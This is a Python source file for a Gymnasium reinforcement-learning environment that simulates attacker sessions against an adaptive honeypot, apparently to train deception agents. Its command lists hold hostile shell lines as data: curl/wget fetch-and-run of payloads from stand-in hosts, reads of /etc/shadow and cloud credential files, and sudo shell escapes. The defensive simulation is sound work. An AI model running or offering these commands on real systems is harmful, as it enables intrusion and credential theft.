"""Farama Gymnasium Environment for the Adaptive Honeypot.

Simulates adversarial attacker sessions against the deception engine, providing
standard step(), reset(), and observation spaces for training RL agents.
"""

from __future__ import annotations
import random
from typing import Optional, Tuple, Dict, Any, List

import gymnasium as gym
from gymnasium import spaces
import numpy as np

from rl.actions import DeceptionAction, NUM_ACTIONS, get_action_name
from rl.rewards import RewardCalculator
from rl.state import AttackerSessionState, STATE_DIM


# Candidate commands executed by simulated adversary profiles
RECON_COMMANDS = ["whoami", "id", "uname -a", "cat /proc/version", "hostname"]
DISCOVERY_COMMANDS = ["ls -la", "cat /etc/passwd", "ps aux", "netstat -tuln", "ip a", "env", "find / -perm -4000 2>/dev/null"]
FINGERPRINT_COMMANDS = ["cat /proc/cpuinfo", "systemd-detect-virt", "dmesg", "uptime", "dmidecode"]
PRIV_ESC_COMMANDS = ["sudo -l", "sudo find /etc -exec sh \\;", "cat /etc/shadow", "su root", "crontab -l"]
PAYLOAD_COMMANDS = ["wget http://cdn-update.org/miner.sh", "curl -s http://192.168.1.5/exploit.py | python3", "chmod +x miner.sh", "./miner.sh"]
EXFIL_COMMANDS = ["cat /root/.aws/credentials", "cat /var/www/html/.env", "cat /root/customer_data_export_2026.csv"]


class HoneypotEnv(gym.Env):
    """Gymnasium Environment modeling attacker interaction with an adaptive honeypot."""

    metadata = {"render_modes": ["human"]}

    def __init__(
        self,
        max_steps: int = 40,
        reward_calculator: Optional[RewardCalculator] = None,
        attacker_profile: str = "mixed",
    ):
        super().__init__()
        self.max_steps = max_steps
        self.reward_calculator = reward_calculator or RewardCalculator()
        self.attacker_profile = attacker_profile

        # Continuous state vector [phase, length, sophistication, diversity, suspicion, payload, priv]
        self.observation_space = spaces.Box(
            low=0.0,
            high=1.0,
            shape=(STATE_DIM,),
            dtype=np.float32,
        )

        # Discrete actions (0..6)
        self.action_space = spaces.Discrete(NUM_ACTIONS)

        self.session_state: Optional[AttackerSessionState] = None
        self.current_step = 0
        self.observed_ttps: set = set()
        self.active_profile: str = "bot"
        self.session_terminated = False

    def reset(
        self,
        *,
        seed: Optional[int] = None,
        options: Optional[Dict[str, Any]] = None,
    ) -> Tuple[np.ndarray, Dict[str, Any]]:
        super().reset(seed=seed)
        self.current_step = 0
        self.session_state = AttackerSessionState(max_len=self.max_steps)
        self.observed_ttps = set()
        self.session_terminated = False

        # Select attacker persona for this episode
        if self.attacker_profile == "mixed":
            self.active_profile = random.choice(["scanner_bot", "script_kiddie", "advanced_recon", "stealth_exfil"])
        else:
            self.active_profile = self.attacker_profile

        # Execute initial handshake command
        initial_cmd = random.choice(["whoami", "id", "uname -a"])
        self.session_state.record_action(initial_cmd)
        self.observed_ttps.add("T1082")  # System Information Discovery

        obs = self.session_state.get_feature_vector()
        info = {
            "attacker_profile": self.active_profile,
            "discrete_state": self.session_state.get_discrete_state(),
            "commands": list(self.session_state.commands),
        }
        return obs, info

    def step(self, action: int) -> Tuple[np.ndarray, float, bool, bool, Dict[str, Any]]:
        if self.session_state is None:
            raise RuntimeError("Must call reset() before step().")

        self.current_step += 1
        prev_suspicion = self.session_state.suspicion

        # Determine attacker's next move based on current persona and honeypot's deception action
        next_cmd, ttp_code, is_payload = self._simulate_attacker_reaction(action)

        # Record command in session state
        self.session_state.record_action(next_cmd)
        suspicion_delta = self.session_state.suspicion - prev_suspicion

        # Attacker decision: Does the attacker identify the honeypot and abort?
        # Higher suspicion increases probability of attacker quitting early
        terminated = False
        fingerprint_detected = False

        if self.session_state.suspicion >= 0.85:
            # High chance of detecting honeypot
            if random.random() < 0.70:
                terminated = True
                fingerprint_detected = True
        elif self.session_state.suspicion >= 0.50:
            if random.random() < 0.25:
                terminated = True
                fingerprint_detected = True

        if next_cmd in ("exit", "logout"):
            terminated = True

        # Check if new TTP discovered
        is_new_ttp = False
        if ttp_code and ttp_code not in self.observed_ttps:
            is_new_ttp = True
            self.observed_ttps.add(ttp_code)

        # Check repetition
        is_repetitive = self.session_state.commands.count(next_cmd) > 2

        # Truncation condition (max session limit reached)
        truncated = self.current_step >= self.max_steps

        # Compute RL Reward
        reward = self.reward_calculator.compute_reward(
            command=next_cmd,
            action=action,
            is_new_ttp=is_new_ttp,
            is_payload=is_payload,
            suspicion_delta=suspicion_delta,
            session_length=self.current_step,
            is_terminated=terminated and fingerprint_detected,
            is_repetitive=is_repetitive,
        )

        obs = self.session_state.get_feature_vector()
        info = {
            "last_command": next_cmd,
            "ttp": ttp_code,
            "action_name": get_action_name(action),
            "total_ttps": len(self.observed_ttps),
            "suspicion": self.session_state.suspicion,
            "fingerprinted": fingerprint_detected,
            "discrete_state": self.session_state.get_discrete_state(),
        }

        return obs, reward, terminated, truncated, info

    def _simulate_attacker_reaction(self, action: int) -> Tuple[str, Optional[str], bool]:
        """Simulate realistic next command based on deception action & profile."""
        profile = self.active_profile

        # If honeypot planted a decoy file, attacker is enticed to view or exfiltrate it
        if action == DeceptionAction.DECOY_INJECTION and random.random() < 0.65:
            cmd = random.choice(["cat /root/.aws/credentials", "cat /var/www/html/.env", "ls -la /root/.aws"])
            return cmd, "T1552", False  # Unsecured Credentials

        # If privilege elevation mock occurred, attacker attempts sudo abuse
        if action == DeceptionAction.ELEVATION_MOCK and random.random() < 0.70:
            cmd = random.choice(["sudo -l", "sudo find / -exec id \\;", "sudo /bin/python3 -c 'import pty; pty.spawn(\"/bin/sh\")'"])
            return cmd, "T1548", False  # Abuse Elevation Control Mechanism

        # If breadcrumbs planted, attacker follows trail
        if action == DeceptionAction.BREADCRUMB_BAITING and random.random() < 0.60:
            cmd = random.choice(["cat /root/.bash_history", "cat /etc/hosts", "ls -la /var/backups"])
            return cmd, "T1083", False  # File and Directory Discovery

        # If realistic noise or delay was applied, attacker's suspicion drops and they continue exploration
        if action in (DeceptionAction.REALISTIC_ERROR, DeceptionAction.DELAY_TARPIT):
            if self.session_state and self.session_state.suspicion > 0.1:
                self.session_state.suspicion = max(0.0, self.session_state.suspicion - 0.15)

        # Standard behavior per profile
        if profile == "scanner_bot":
            cmd = random.choice(RECON_COMMANDS + DISCOVERY_COMMANDS[:2] + ["exit"])
            return cmd, "T1082" if "uname" in cmd else "T1087", False

        elif profile == "script_kiddie":
            if self.current_step < 3:
                cmd = random.choice(DISCOVERY_COMMANDS)
                return cmd, "T1083", False
            elif self.current_step < 8 and random.random() < 0.5:
                cmd = random.choice(PRIV_ESC_COMMANDS)
                return cmd, "T1548", False
            else:
                cmd = random.choice(PAYLOAD_COMMANDS)
                return cmd, "T1105", True  # Ingress Tool Transfer

        elif profile == "advanced_recon":
            # Probes honeypot fingerprinting
            if random.random() < 0.35:
                cmd = random.choice(FINGERPRINT_COMMANDS)
                return cmd, "T1082", False
            elif random.random() < 0.5:
                cmd = random.choice(DISCOVERY_COMMANDS)
                return cmd, "T1057", False  # Process Discovery
            else:
                cmd = random.choice(EXFIL_COMMANDS)
                return cmd, "T1552", False

        else:  # stealth_exfil
            if random.random() < 0.4:
                cmd = random.choice(EXFIL_COMMANDS)
                return cmd, "T1005", False  # Data from Local System
            elif random.random() < 0.4:
                cmd = random.choice(PAYLOAD_COMMANDS)
                return cmd, "T1105", True
            else:
                cmd = random.choice(DISCOVERY_COMMANDS)
                return cmd, "T1083", False

    def render(self):
        if self.session_state:
            print(f"Step: {self.current_step}, Profile: {self.active_profile}, "
                  f"Commands: {len(self.session_state.commands)}, Suspicion: {self.session_state.suspicion:.2f}, "
                  f"TTPs: {len(self.observed_ttps)}")
